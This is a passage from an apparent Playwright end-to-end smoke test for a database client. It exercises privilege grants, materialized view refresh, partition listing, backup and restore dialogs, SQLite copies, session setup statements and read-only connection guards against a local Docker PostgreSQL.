    // Some columns of a table: the core names them after each privilege.
    await privileges.getByRole("radio", { name: "Grant", exact: true }).check();
    await privileges.getByLabel("On", { exact: true }).selectOption("column");
    await privileges.getByLabel("Schema", { exact: true }).fill("public");
    await privileges.getByLabel("Table", { exact: true }).fill("orders");
    await privileges.getByLabel("Columns", { exact: true }).fill("id, Total");
    await privileges.getByRole("group", { name: "Privileges" }).getByLabel("SELECT", { exact: true }).check();
    await privileges.getByRole("group", { name: "Privileges" }).getByLabel("UPDATE", { exact: true }).check();
    await privileges.getByLabel("SQL that will run").filter({ hasText: "GRANT SELECT (id, \"Total\"), UPDATE (id, \"Total\") ON TABLE public.orders TO smoke_account;" }).waitFor();
    await shot("sdb-229-column-privileges");
    await darkShot("sdb-229-column-privileges-dark");
    await privileges.getByRole("button", { name: "Close", exact: true }).click();
    await privileges.waitFor({ state: "detached" });
    // Delete on the row asks to drop it; Cancel has the focus.
    await roleRow.focus();
    await page.keyboard.press("Delete");
    const dropRole = page.getByRole("dialog", { name: "Drop smoke_account?" });
    await dropRole.getByLabel("SQL that will run").filter({ hasText: "DROP ROLE smoke_account;" }).waitFor();
    await shot("sdb-25-drop");
    await dropRole.getByRole("button", { name: "Drop", exact: true }).click();
    await roleRow.waitFor({ state: "detached" });
  }

  // Needs (e2e/steps.mjs): in the explorer's PostgreSQL session the accounts step opened.
  step("maintenance: refresh a materialized view from the explorer, its SQL shown first and run in a tab of its own (SDB-392)", { needs: ["accounts: a new role with its password masked, locked and dropped from the explorer"] });
  {
    const pgNode = page.locator('.node:has(> .connection-row:has-text("Postgres (Docker)"))');
    // A materialized view to refresh, made in a tab of the connection the explorer opened.
    const makePanel = await newQuery("Postgres (Docker)", "create materialized view if not exists public.smoke_mv as select 1 as id;");
    await run(makePanel);
    await makePanel.getByText("Statement 1: OK", { exact: false }).first().waitFor();
    await page.keyboard.press("Control+w");
    const publicSchema = pgNode.getByRole("button", { name: "Expand or collapse schema public", exact: true });
    if ((await publicSchema.getAttribute("aria-expanded")) !== "true") await publicSchema.click();
    // Read the schema again: the view is new.
    await publicSchema.focus();
    await page.keyboard.press("F5");
    const viewsFolder = pgNode.getByRole("button", { name: "Expand or collapse Materialized views", exact: true });
    if ((await viewsFolder.getAttribute("aria-expanded")) !== "true") await viewsFolder.click();
    const viewRow = pgNode.locator(".row", { hasText: "smoke_mv" }).first();
    await viewRow.click({ button: "right" });
    await page.getByRole("menuitem", { name: "Maintenance" }).click();
    await page.getByRole("menuitem", { name: "Refresh materialized view…" }).click();
    const refresh = page.getByRole("dialog", { name: "Refresh materialized view: smoke_mv" });
    await refresh.getByLabel("SQL that will run").filter({ hasText: "REFRESH MATERIALIZED VIEW public.smoke_mv;" }).waitFor();
    await refresh.getByLabel("WITH NO DATA: leave it empty until the next refresh").check();
    await refresh.getByLabel("SQL that will run").filter({ hasText: "REFRESH MATERIALIZED VIEW public.smoke_mv WITH NO DATA;" }).waitFor();
    await refresh.getByLabel("WITH NO DATA: leave it empty until the next refresh").uncheck();
    await refresh.getByLabel("SQL that will run").filter({ hasText: "REFRESH MATERIALIZED VIEW public.smoke_mv;" }).waitFor();
    await shot("sdb-392-refresh-materialized-view");
    // Run: a new tab with the statement, run as shown through the guard.
    await refresh.getByRole("button", { name: "Run in a new tab", exact: true }).click();
    await refresh.waitFor({ state: "detached" });
    const ranPanel = page.locator(".tab-panel:not([hidden])");
    await ranPanel.getByText("Statement 1: OK", { exact: false }).first().waitFor();
    assert.equal((await ranPanel.locator(".cm-content").innerText()).trim(), "REFRESH MATERIALIZED VIEW public.smoke_mv;");
    await replaceQuery(ranPanel, "drop materialized view public.smoke_mv;");
    await run(ranPanel);
    // A DROP: the guard asks first.
    const dropRisk = page.getByRole("dialog", { name: "Run these statements?" });
    await dropRisk.getByRole("button", { name: "Run anyway", exact: true }).click();
    await dropRisk.waitFor({ state: "detached" });
    // The messages of the refresh are still there until the drop starts: give it that moment,
    // then wait for it to end before closing the tab.
    await page.waitForTimeout(500);
    await page.waitForFunction(() => !document.querySelector(".tab-panel:not([hidden]) .editor-action-cancel"));
    await ranPanel.getByText("Statement 1: OK", { exact: false }).first().waitFor();
    await page.keyboard.press("Control+w");
  }

  // Needs (e2e/steps.mjs): in the explorer's PostgreSQL session the accounts step opened.
  step("object details: a partitioned table's Partitions tab and node in the explorer (SDB-393)", { needs: ["accounts: a new role with its password masked, locked and dropped from the explorer"] });
  {
    const created = await newQuery(
      "Postgres (Docker)",
      "drop table if exists smoke_part;\n" +
        "create table smoke_part (id int, at date) partition by range (at);\n" +
        "create table smoke_part_2025 partition of smoke_part for values from ('2025-01-01') to ('2026-01-01');",
    );
    await run(created);
    await page.getByRole("button", { name: "Run anyway" }).click();
    await created.getByText("Statement 3: OK", { exact: false }).first().waitFor();
    // The test PostgreSQL is shared: a failure below still drops the table, as far as it can.
    const dropPart = async () => {
      await replaceQuery(created, "drop table if exists smoke_part;");
      await run(created);
      await page.getByRole("button", { name: "Run anyway" }).click();
      await created.getByText("Statement 1: OK", { exact: false }).first().waitFor();
    };
    try {
      await (await connectionMenu("Postgres (Docker)")).getByRole("menuitem", { name: "Refresh all schemas" }).click();
      const pgNode = page.locator('.node:has(> .connection-row:has-text("Postgres (Docker)"))');
      const partRow = pgNode.getByRole("button", { name: "Expand or collapse smoke_part", exact: true });
      const publicSchema = pgNode.getByRole("button", { name: "Expand or collapse schema public", exact: true });
      if ((await publicSchema.getAttribute("aria-expanded")) !== "true") await publicSchema.click();
      const tables = pgNode.getByRole("button", { name: "Expand or collapse Tables", exact: true }).first();
      if ((await tables.getAttribute("aria-expanded")) !== "true") await tables.click();
      await partRow.waitFor();
      await partRow.locator(".twisty").click();
      // A partitioned table always has its Partitions: listed when the engine tells them. It is the
      // only partitioned table open in the explorer.
      const partitionsFolder = pgNode.getByRole("button", { name: "Expand or collapse Partitions", exact: true });
      await partitionsFolder.dblclick();
      const partitions = page.getByRole("region", { name: "Partitions of smoke_part" });
      // The pinned plugin may not list partitions yet (its protocol is older than 1.2): it says so.
      await partitions.getByText("smoke_part_2025").or(partitions.getByText("does not list partitions yet", { exact: false })).first().waitFor();
      await shot("sdb-393-partitions");
      await page.keyboard.press("Control+w");
      await partitions.waitFor({ state: "detached" });
      await partRow.locator(".twisty").click();
    } catch (error) {
      await page.keyboard.press("Escape").catch(() => {});
      await created.locator(".cm-content").click({ timeout: 5_000 }).then(dropPart, () => {}).catch(() => {});
      throw error;
    }
    await dropPart();
    await page.locator(".tabbar .tab.active .close").click();
  }

  step("backup and restore: the vendor's tools found or reported missing, a live log, a confirmed restore (ADR-049)");
  {
    // The explorer opened Postgres (Docker) in the accounts step: its menu has the backups.
    const noTools = join(userDir, "no-db-tools");
    const backups = join(userDir, "backups");
    mkdirSync(noTools, { recursive: true });
    mkdirSync(backups, { recursive: true });
    // Real client tools only when the machine has them (SPELAION_SMOKE_DB_TOOLS: their folder).
    const realTools = process.env.SPELAION_SMOKE_DB_TOOLS ?? null;

    await (await connectionMenu("Postgres (Docker)")).getByRole("menuitem", { name: "Back up…" }).click();
    const backupDialog = page.getByRole("dialog", { name: "Back up Postgres (Docker)" });
    await backupDialog.waitFor();
    // A folder without the tools: the core says which one is missing and where it looked.
    await backupDialog.getByLabel("Folder of the client tools", { exact: true }).fill(noTools);
    await backupDialog.getByText(/pg_dump was not found/).waitFor();
    await backupDialog.getByLabel("Folder", { exact: true }).fill(backups);
    await backupDialog.getByText(/Could not prepare the backup: pg_dump was not found/).waitFor();
    assert.ok(await backupDialog.getByRole("button", { name: "Back up", exact: true }).isDisabled());
    // Tar archives have no compression level. (A select's name ends with its chosen option.)
    const format = backupDialog.getByRole("combobox", { name: /^Format/ });
    await format.selectOption("tar");
    assert.ok(await backupDialog.getByRole("combobox", { name: /^Compression/ }).isDisabled());
    await format.selectOption("custom");
    await shot("sdb-20-backup-missing-tools-light");
    await lookOf("dark");
    await shot("sdb-20-backup-missing-tools-dark");
    await lookOf("light");
    if (realTools) {
      await backupDialog.getByLabel("Folder of the client tools", { exact: true }).fill(realTools);
      await backupDialog.locator(".backup-path").waitFor();
      await backupDialog.getByRole("button", { name: "Back up", exact: true }).click();
      await backupDialog.getByText(/^Backed up /).waitFor({ timeout: 120_000 });
      const log = await backupDialog.getByRole("log", { name: "Tool output" }).textContent();
      assert.ok(log.includes("--dbname="), "the command line is shown");
      assert.ok(!log.includes("spelaion@") && !/password=spelaion/i.test(log), "no password in the log");
      await shot("sdb-20-backup-log-light");
      await lookOf("dark");
      await shot("sdb-20-backup-log-dark");
      await lookOf("light");
    }
    await backupDialog.getByRole("button", { name: "Close", exact: true }).click();
    await backupDialog.waitFor({ state: "detached" });

    await (await connectionMenu("Postgres (Docker)")).getByRole("menuitem", { name: "Restore…" }).click();
    const restoreDialog = page.getByRole("dialog", { name: "Restore into Postgres (Docker)" });
    await restoreDialog.waitFor();
    const sqlFile = join(userDir, "smoke-restore.sql");
    writeFileSync(sqlFile, "CREATE TABLE IF NOT EXISTS smoke_restored (id int);\n");
    await restoreDialog.getByLabel("Folder of the client tools", { exact: true }).fill(noTools);
    await page.evaluate((path) => { window.__spelaionOpenPath = path; }, sqlFile);
    await restoreDialog.getByRole("button", { name: "Choose file…" }).click();
    await page.evaluate(() => { delete window.__spelaionOpenPath; });
    assert.equal(await restoreDialog.getByLabel("Backup file", { exact: true }).inputValue(), sqlFile);
    await restoreDialog.getByRole("button", { name: "Restore…", exact: true }).click();
    await restoreDialog.getByText(/Could not prepare the restore: psql was not found/).waitFor();
    await restoreDialog.getByRole("list", { name: "Client tools" }).getByText(/psql was not found/).waitFor();
    await shot("sdb-20-restore-missing-tools-light");
    await lookOf("dark");
    await shot("sdb-20-restore-missing-tools-dark");
    await lookOf("light");
    if (realTools) {
      await restoreDialog.getByLabel("Folder of the client tools", { exact: true }).fill(realTools);
      await restoreDialog.getByText("psql (PostgreSQL)", { exact: false }).waitFor();
      await restoreDialog.getByRole("button", { name: "Restore…", exact: true }).click();
      // The confirmation names the file and the tool, and Cancel has the focus.
      const confirm = page.getByRole("dialog", { name: /^Restore into .*\?$/ });
      await confirm.waitFor();
      await confirm.getByText("psql runs the file's backslash commands", { exact: false }).waitFor();
      await page.waitForFunction(() => document.activeElement?.textContent === "Cancel");
      await shot("sdb-20-restore-confirm-light");
      await lookOf("dark");
      await shot("sdb-20-restore-confirm-dark");
      await lookOf("light");
      await confirm.getByRole("button", { name: "Restore", exact: true }).click();
      await restoreDialog.getByText(/^Restored in /).waitFor({ timeout: 120_000 });
      await shot("sdb-20-restore-log");
    }
    await restoreDialog.getByRole("button", { name: "Close", exact: true }).click();
    await restoreDialog.waitFor({ state: "detached" });
  }

  step("SQLite copy with VACUUM INTO, and an .sql file run with its confirmation and progress (ADR-049)");
  {
    const copies = join(userDir, "sqlite-copies");
    mkdirSync(copies, { recursive: true });
    await (await connectionMenu("Shop (SQLite)")).getByRole("menuitem", { name: "Back up…" }).click();
    const copyDialog = page.getByRole("dialog", { name: "Back up Shop (SQLite)" });
    await copyDialog.waitFor();
    assert.equal(await copyDialog.getByRole("list", { name: "Client tools" }).count(), 0, "SQLite needs no client tools");
    await copyDialog.getByLabel("Folder", { exact: true }).fill(copies);
    await copyDialog.locator(".backup-path").filter({ hasText: ".sqlite" }).waitFor();
    await copyDialog.getByRole("button", { name: "Back up", exact: true }).click();
    await copyDialog.getByText(/^Backed up /).waitFor({ timeout: 60_000 });
    assert.ok((await copyDialog.getByRole("log", { name: "Tool output" }).textContent()).includes("VACUUM INTO"));
    assert.ok(readdirSync(copies).some((name) => name.endsWith(".sqlite")), "the copy was written");
    assert.ok(!readdirSync(copies).some((name) => name.endsWith(".part")));
    await shot("sdb-20-sqlite-copy-light");
    await copyDialog.getByRole("button", { name: "Close", exact: true }).click();
    await copyDialog.waitFor({ state: "detached" });
    // A SQLite copy is a database of its own: there is no Restore… for it.
    const shopMenu = await connectionMenu("Shop (SQLite)");
    assert.equal(await shopMenu.getByRole("menuitem", { name: "Restore…" }).count(), 0);
    await shopMenu.getByRole("menuitem", { name: "Run SQL file…" }).click();
    const runDialog = page.getByRole("dialog", { name: "Run a SQL file on Shop (SQLite)" });
    await runDialog.waitFor();
    const sqlFile = join(userDir, "smoke-run.sql");
    const lines = ["create table smoke_run (id integer primary key, name text);"];
    for (let i = 1; i <= 200; i++) lines.push(`insert into smoke_run (name) values ('row ${i}');`);
    lines.push("drop table smoke_run;");
    writeFileSync(sqlFile, lines.join("\n") + "\n");
    await page.evaluate((path) => { window.__spelaionOpenPath = path; }, sqlFile);
    await runDialog.getByRole("button", { name: "Choose file…" }).click();
    await page.evaluate(() => { delete window.__spelaionOpenPath; });
    await runDialog.getByText("202 statements,", { exact: false }).waitFor();
    await runDialog.getByRole("button", { name: "Run…", exact: true }).click();
    const confirmRun = page.getByRole("dialog", { name: "Run smoke-run.sql?" });
    await confirmRun.waitFor();
    // The editor's guard would ask about the DROP: the confirmation says so; Cancel has the focus.
    await confirmRun.getByRole("list", { name: "Statements the editor would ask about" }).getByText("DROP", { exact: false }).waitFor();
    await page.waitForFunction(() => document.activeElement?.textContent === "Cancel");
    await shot("sdb-20-run-file-confirm-light");
    await lookOf("dark");
    await shot("sdb-20-run-file-confirm-dark");
    await lookOf("light");
    await confirmRun.getByRole("button", { name: "Run file", exact: true }).click();
    await runDialog.getByText(/^Ran 202 statements in /).waitFor({ timeout: 60_000 });
    await shot("sdb-20-run-file-done-light");
    await lookOf("dark");
    await shot("sdb-20-run-file-done-dark");
    await lookOf("light");
    await runDialog.getByRole("button", { name: "Close", exact: true }).click();
    await runDialog.waitFor({ state: "detached" });
  }

  // Needs (e2e/steps.mjs): on the PostgreSQL tab the direct PostgreSQL step opened.
  step("session setup: a default schema and setup statements open tabs in that schema, and a write in it or in the editor is refused on a read-only connection", { needs: ["direct PostgreSQL: password asked in a dialog"] });
  // ADR-037. A schema of its own on the Docker PostgreSQL, made from the tab still open there.
  await replaceQuery(
    panel,
    "drop schema if exists smoke_setup cascade;\ncreate schema smoke_setup;\ncreate table smoke_setup.only_here (id int);\ninsert into smoke_setup.only_here values (42);",
  );
  await run(panel);
  // The DROP is asked about first, as any risky statement (guard.rs).
  const dropSetup = page.getByRole("dialog", { name: "Run these statements?" });
  await dropSetup.getByRole("button", { name: "Run anyway" }).click();
  await dropSetup.waitFor({ state: "detached" });
  await panel.getByText("4 statements: 4 OK", { exact: false }).first().waitFor();
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  {
    let wizard = page.locator(".modal.wizard");
    // SDB-169: CockroachDB is a kind of PostgreSQL connection, starting from its own port,
    // user and database; the form is PostgreSQL's.
    await wizard.locator(".engine-card", { hasText: "CockroachDB" }).click();
    await wizard.getByRole("heading", { name: "New CockroachDB connection" }).waitFor();
    assert.equal(await wizard.getByLabel("Port", { exact: true }).inputValue(), "26257");
    assert.equal(await wizard.getByLabel("User", { exact: true }).inputValue(), "root");
    assert.equal(await wizard.getByLabel("Database", { exact: true }).inputValue(), "defaultdb");
    assert.deepEqual(await wizard.getByRole("tab").allTextContents(), ["Main", "SSL", "SSH", "Kubernetes", "Session", "Options"]);
    await shot("sdb-169-cockroachdb-form");
    await wizard.getByRole("button", { name: "Back", exact: true }).click();
    await wizard.locator(".engine-card", { hasText: "PostgreSQL" }).click();
    await wizard.getByRole("heading", { name: "New PostgreSQL connection" }).waitFor();
    // Back to the picker cleared the kind: PostgreSQL starts empty.
    assert.equal(await wizard.getByLabel("Port", { exact: true }).inputValue(), "");
    assert.deepEqual(await wizard.getByRole("tab").allTextContents(), ["Main", "SSL", "SSH", "Kubernetes", "Session", "Options"]);
    await wizard.getByLabel("Name", { exact: true }).fill("PG session setup");
    await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
    await wizard.getByLabel("Port", { exact: true }).fill("15432");
    await wizard.getByLabel("Database", { exact: true }).fill("spelaion");
    await wizard.getByLabel("User", { exact: true }).fill("spelaion");
    await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
    await wizard.getByRole("tab", { name: "Session" }).click();
    // What each engine can set comes from the core: PostgreSQL has a schema and four levels.
    const isolation = wizard.getByLabel("Isolation level", { exact: true });
    assert.deepEqual(await isolation.locator("option").allTextContents(), ["The server's default", "Read uncommitted", "Read committed", "Repeatable read", "Serializable"]);
    const ignoreErrors = wizard.getByRole("checkbox", { name: "Ignore errors in these statements" });
    assert.ok(await ignoreErrors.isDisabled(), "nothing to ignore without setup statements");
    await wizard.getByLabel("Default schema", { exact: true }).fill("smoke_setup");
    await isolation.selectOption("repeatable-read");
    // By its name: once it holds text, Chromium's accessible name for a textarea inside its
    // label includes that text, so an exact label no longer finds it.
    const setupStatements = wizard.locator('textarea[name="sessionSetup"]');
    await setupStatements.fill("SET search_path TO smoke_setup, public;\nSELECT sdb100_missing_column;");
    await wizard.getByRole("tab", { name: "Main" }).click();
    await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
    await wizard.getByRole("button", { name: "Test connection" }).click();
    await wizard.locator(".test-log .step.failed", { hasText: "Session setup" }).getByText(/statement 2 of 2 failed/).waitFor();
    // The test log takes the bottom of the form: close it so the Session tab has its room.
    await wizard.getByRole("button", { name: "Close the test log" }).click();
    await wizard.locator(".test-log").waitFor({ state: "detached" });
    await wizard.getByRole("tab", { name: "Session" }).click();
    await setupStatements.fill("SET search_path TO smoke_setup, public;\nSET TIME ZONE 'UTC';");
    assert.ok(!(await ignoreErrors.isDisabled()));
    await shot("sdb-14-session-tab");
    await wizard.getByRole("tab", { name: "Options" }).click();
    await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
    await wizard.getByRole("button", { name: "Save", exact: true }).click();
    await wizard.waitFor({ state: "detached" });
    await page.locator(".connection-row", { hasText: "PG session setup" }).waitFor();
    const saved = readFileSync(join(userDir, "connections", "pg-session-setup.toml"), "utf8");
    assert.match(saved, /\[session\]/);
    assert.match(saved, /schema = "smoke_setup"/);
    assert.match(saved, /isolation = "repeatable-read"/);
    assert.match(saved, /SET TIME ZONE 'UTC';/);

    // The tab opens in that schema, with the setup's settings: unqualified names are found there.
    const setupPanel = await newQuery(
      "PG session setup",
      "select id, current_schema() as in_schema, current_setting('TimeZone') as tz, current_setting('transaction_isolation') as iso from only_here;",
    );
    await run(setupPanel);
    await page.getByRole("dialog").getByText("Password for PG session setup").waitFor();
    await page.getByLabel("Password", { exact: true }).fill("spelaion");
    await page.getByRole("button", { name: "Connect", exact: true }).click();
    await setupPanel.locator(ROWS, { hasText: "1 row" }).waitFor();
    const schemaPicker = setupPanel.getByRole("combobox", { name: "Schema", exact: true });
    await page.waitForFunction(() => document.querySelector('.tab-panel:not([hidden]) select[name="schema"]')?.value === "smoke_setup");
    assert.ok((await schemaPicker.locator("option").allTextContents()).includes("public"));
    // The setup's SELECTs and SETs are not the user's queries: no setup error banner, no extra results.
    assert.equal(await setupPanel.locator(".setup-skipped").count(), 0);
    await shot("sdb-14-schema-picker");
    // Switching the picker changes only this tab's session.
    await schemaPicker.selectOption("public");
    await page.waitForFunction(() => document.querySelector('.tab-panel:not([hidden]) select[name="schema"]')?.value === "public");
    await replaceQuery(setupPanel, "select current_schema() as in_schema;");
    await run(setupPanel);
    await setupPanel.locator(ROWS, { hasText: "1 row" }).waitFor();
    await schemaPicker.selectOption("smoke_setup");
    await page.waitForFunction(() => document.querySelector('.tab-panel:not([hidden]) select[name="schema"]')?.value === "smoke_setup");

    // A setup statement that writes is refused on a read-only connection, before anything is saved.
    await (await connectionMenu("PG session setup")).getByRole("menuitem", { name: "Edit…" }).click();
    wizard = page.locator(".modal.wizard");
    await wizard.getByRole("heading", { name: "Edit PG session setup" }).waitFor();
    await wizard.getByRole("tab", { name: "Options" }).click();
    await wizard.getByRole("checkbox", { name: "Read-only", exact: true }).check();
    await wizard.getByRole("tab", { name: "Session" }).click();
    await wizard.getByText("may only read and change session settings", { exact: false }).waitFor();
    // Its label wraps it, so its accessible name includes the text it holds: found by name.
    const setupBox = wizard.locator('textarea[name="sessionSetup"]');
    assert.equal(await setupBox.inputValue(), "SET search_path TO smoke_setup, public;\nSET TIME ZONE 'UTC';");
    await setupBox.fill("SET search_path TO smoke_setup, public;\ninsert into smoke_setup.only_here values (1);");
    await wizard.getByRole("checkbox", { name: "Ignore errors in these statements" }).check();
    await wizard.getByRole("button", { name: "Save changes" }).click();
    await wizard.locator(".test-result .error", { hasText: "statement 2 of 2 cannot run on this session" }).waitFor();
    await shot("sdb-14-refused-on-read-only");
    await wizard.getByRole("button", { name: "Cancel", exact: true }).click();
    await wizard.waitFor({ state: "detached" });
    assert.doesNotMatch(readFileSync(join(userDir, "connections", "pg-session-setup.toml"), "utf8"), /insert into/);

    // A read-only connection refuses a write typed in the editor (ADR-053): before anything
    // runs, without asking first (it could not run anyway), naming the statement.
    await (await connectionMenu("PG session setup")).getByRole("menuitem", { name: "Edit…" }).click();
    wizard = page.locator(".modal.wizard");
    await wizard.getByRole("heading", { name: "Edit PG session setup" }).waitFor();
    await wizard.getByRole("tab", { name: "Options" }).click();
    await wizard.getByRole("checkbox", { name: "Read-only", exact: true }).check();
    await wizard.getByRole("button", { name: "Save changes" }).click();
    await wizard.waitFor({ state: "detached" });
    assert.match(readFileSync(join(userDir, "connections", "pg-session-setup.toml"), "utf8"), /read_only = true/);
    const readOnlyPanel = await newQuery("PG session setup", "select id from only_here;\ndelete from only_here;");
    await run(readOnlyPanel);
    const readOnlyPassword = page.getByRole("dialog").getByText("Password for PG session setup");
    const refusal = readOnlyPanel.locator(".error-box", { hasText: "the connection is read-only, so nothing was run" });
    await Promise.race([readOnlyPassword.waitFor(), refusal.waitFor()]);
    if (await readOnlyPassword.isVisible()) {
      await page.getByLabel("Password", { exact: true }).fill("spelaion");
      await page.getByRole("button", { name: "Connect", exact: true }).click();
    }
    await refusal.waitFor();
    await readOnlyPanel.locator(".error-box", { hasText: 'statement 2, "delete from only_here"' }).waitFor();
    assert.equal(await page.getByRole("dialog", { name: "Run these statements?" }).count(), 0);
    await shot("sdb-131-write-refused");
    await setTheme("dark", "dark");
    await refusal.waitFor();
    await shot("sdb-131-write-refused-dark");
    await setTheme("light", "light");
    // Nothing ran: the row is still there, and reads still run.
    await replaceQuery(readOnlyPanel, "select id from only_here;");
    await run(readOnlyPanel);
    await readOnlyPanel.locator(ROWS, { hasText: "1 row" }).waitFor();
    // Its result has no row edit bar, and says why (ADR-099, point 8).
    await readOnlyPanel.locator(".result-read-only", { hasText: "Read-only: the connection is read-only" }).waitFor();
    assert.equal(await readOnlyPanel.getByRole("button", { name: "Add row" }).count(), 0);
    await page.locator(".tabbar .tab.active .close").click();
    // Writable again, so the cleanup below can drop the schema.
    await (await connectionMenu("PG session setup")).getByRole("menuitem", { name: "Edit…" }).click();
    wizard = page.locator(".modal.wizard");
    await wizard.getByRole("heading", { name: "Edit PG session setup" }).waitFor();
    await wizard.getByRole("tab", { name: "Options" }).click();
    await wizard.getByRole("checkbox", { name: "Read-only", exact: true }).uncheck();
    await wizard.getByRole("button", { name: "Save changes" }).click();
    await wizard.waitFor({ state: "detached" });
    assert.doesNotMatch(readFileSync(join(userDir, "connections", "pg-session-setup.toml"), "utf8"), /read_only = true/);

    // Leave the run as it was: the schema, the tab and the connection go.
    await replaceQuery(setupPanel, "drop schema smoke_setup cascade;");
    await run(setupPanel);
    const dropSchema = page.getByRole("dialog", { name: "Run these statements?" });
    await dropSchema.getByRole("button", { name: "Run anyway" }).click();
    await dropSchema.waitFor({ state: "detached" });
    await setupPanel.locator(".editor-action-cancel").waitFor({ state: "detached" });
    await setupPanel.getByText("Statement 1: OK", { exact: false }).first().waitFor();
    await page.locator(".tabbar .tab.active .close").click();
    await page.locator(".connection-row", { hasText: "PG session setup" }).waitFor();
    await (await connectionMenu("PG session setup")).getByRole("menuitem", { name: "Delete…" }).click();
    const deleteSetup = page.getByRole("dialog", { name: "Delete connection?" });
    await deleteSetup.getByRole("button", { name: "Delete connection", exact: true }).click();
    await deleteSetup.waitFor({ state: "detached" });
    await page.locator(".connection-row", { hasText: "PG session setup" }).waitFor({ state: "detached" });
  }

  step("a run of several reads on a read-only connection: every result says the connection is read-only, in the core's words (SDB-600)");
  {
    // A read-only connection of its own on the Docker PostgreSQL, made in the form.
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    const wizard = page.locator(".modal.wizard");
    await wizard.locator(".engine-card", { hasText: "PostgreSQL" }).click();
    await wizard.getByRole("heading", { name: "New PostgreSQL connection" }).waitFor();
    await wizard.getByLabel("Name", { exact: true }).fill("PG read-only results");
    await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
    await wizard.getByLabel("Port", { exact: true }).fill("15432");
    await wizard.getByLabel("Database", { exact: true }).fill("spelaion");
    await wizard.getByLabel("User", { exact: true }).fill("spelaion");
    await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
    await wizard.getByRole("tab", { name: "Options" }).click();
    await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
    await wizard.getByRole("checkbox", { name: "Read-only", exact: true }).check();
    await wizard.getByRole("button", { name: "Save", exact: true }).click();
    await wizard.waitFor({ state: "detached" });
    await page.locator(".connection-row", { hasText: "PG read-only results" }).waitFor();

    // Two reads in one run: the page cannot name either result's statement alone, and still
    // asks the core, whose answer puts the connection's reason first (never "not a plain
    // SELECT of one table", the page's own guess before SDB-600). The reason in the grid's
    // footer is the signal waited for, not the status line's row count.
    const severalPanel = await newQuery("PG read-only results", "select 1 as first_read;\nselect 2 as second_read;");
    await run(severalPanel);
    await page.getByRole("dialog").getByText("Password for PG read-only results").waitFor();
    await page.getByLabel("Password", { exact: true }).fill("spelaion");
    await page.getByRole("button", { name: "Connect", exact: true }).click();
    const reason = severalPanel.locator(".result-read-only", { hasText: "Read-only: the connection is read-only" });
    for (const name of [/^Result 1(?!\d)/, /^Result 2(?!\d)/]) {
      await severalPanel.locator(".result-tabs").getByRole("button", { name }).click();
      await severalPanel.locator(".result-tab-item.active").filter({ has: page.getByRole("button", { name }) }).waitFor();
      await reason.waitFor();
      assert.equal(await severalPanel.locator(".result-read-only", { hasText: "not a plain SELECT of one table" }).count(), 0, `${name}: the connection's reason, not the page's`);
      assert.equal(await severalPanel.getByRole("button", { name: "Add row" }).count(), 0, `${name}: no row edit bar`);
    }
    await shot("sdb-600-several-results-read-only");
    await page.locator(".tabbar .tab.active .close").click();
    await (await connectionMenu("PG read-only results")).getByRole("menuitem", { name: "Delete…" }).click();
    const deleteReadOnly = page.getByRole("dialog", { name: "Delete connection?" });
    await deleteReadOnly.getByRole("button", { name: "Delete connection", exact: true }).click();
    await deleteReadOnly.waitFor({ state: "detached" });
    await page.locator(".connection-row", { hasText: "PG read-only results" }).waitFor({ state: "detached" });
  }

  step("explorer: a PostgreSQL connection's databases, each opened when first expanded (SDB-504)");
  {
    // A personal connection that opens every database of the server (ADR-074), made in the form.
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    const wizard = page.locator(".modal.wizard");
    await wizard.locator(".engine-card", { hasText: "PostgreSQL" }).click();
    await wizard.getByLabel("Name", { exact: true }).fill("PG all databases");
    await wizard.getByLabel("Host", { exact: true }).fill("127.0.0.1");
    await wizard.getByLabel("Port", { exact: true }).fill("15432");
    await wizard.getByLabel("Database", { exact: true }).fill("spelaion");
    await wizard.getByLabel("User", { exact: true }).fill("spelaion");
    await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
    await wizard.getByRole("radiogroup", { name: "Databases" }).getByRole("radio", { name: "Every database of the server" }).check();
    // Its sessions carry a name of their own (the setup runs on every session it opens,
    // ADR-037), so the server counts them apart from any other client of the shared test
    // PostgreSQL: the core's tests open sessions on spelaion_gis too, as "SpelaionDB" (SDB-586).
    const sessionTag = `smoke-sdb504-${process.pid}`;
    await wizard.getByRole("tab", { name: "Session" }).click();
    await wizard.locator('textarea[name="sessionSetup"]').fill(`SET application_name = '${sessionTag}';`);
    await wizard.getByRole("tab", { name: "Options" }).click();
    await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
    await wizard.getByRole("button", { name: "Save", exact: true }).click();
    await wizard.waitFor({ state: "detached" });
    assert.match(readFileSync(join(userDir, "connections", "pg-all-databases.toml"), "utf8"), /all_databases = true/);

    const node = page.locator('.node:has(> .connection-row:has-text("PG all databases"))');
    await node.locator(".connection-row .twisty").click();
    await page.getByRole("dialog").getByText("Password for PG all databases").waitFor();
    await page.getByLabel("Password", { exact: true }).fill("spelaion");
    await page.getByRole("button", { name: "Connect", exact: true }).click();
    // Its own database first, then the server's, never a template.
    const databaseRow = (name) => node.locator(".database-row").filter({ has: page.locator(".label", { hasText: new RegExp(`^${name}$`) }) });
    await databaseRow("spelaion \\(its own\\)").waitFor();
    await databaseRow("spelaion_gis").waitFor();
    assert.equal(await databaseRow("template1").count(), 0, "templates are not listed");
    assert.equal(await node.locator(".database-row").first().locator(".label").innerText(), "spelaion (its own)");

    // Expanding another database opens exactly one more session, on that database: this
    // connection's sessions on it, as the server lists them.
    const sessionsOn = (database) => Number(execFileSync("docker", [
      "compose", "-f", join(root, "testing/docker/compose.yaml"), "exec", "-T", "postgres",
      "psql", "-U", "spelaion", "-d", "spelaion", "-X", "-q", "-tA", "-c",
      `select count(*) from pg_stat_activity where datname = '${database}' and application_name = '${sessionTag}'`,
    ], { encoding: "utf8" }).trim());
    const before = sessionsOn("spelaion_gis");
    assert.equal(before, 0, "no session on a database not expanded yet");
    const gis = databaseRow("spelaion_gis");
    // A `has` locator is resolved inside each candidate, so it starts from its row, not the page.
    const gisNode = node.locator(".database-node").filter({
      has: page.locator(".database-row").filter({ has: page.locator(".label", { hasText: /^spelaion_gis$/ }) }),
    });
    await gis.locator(".twisty").click();
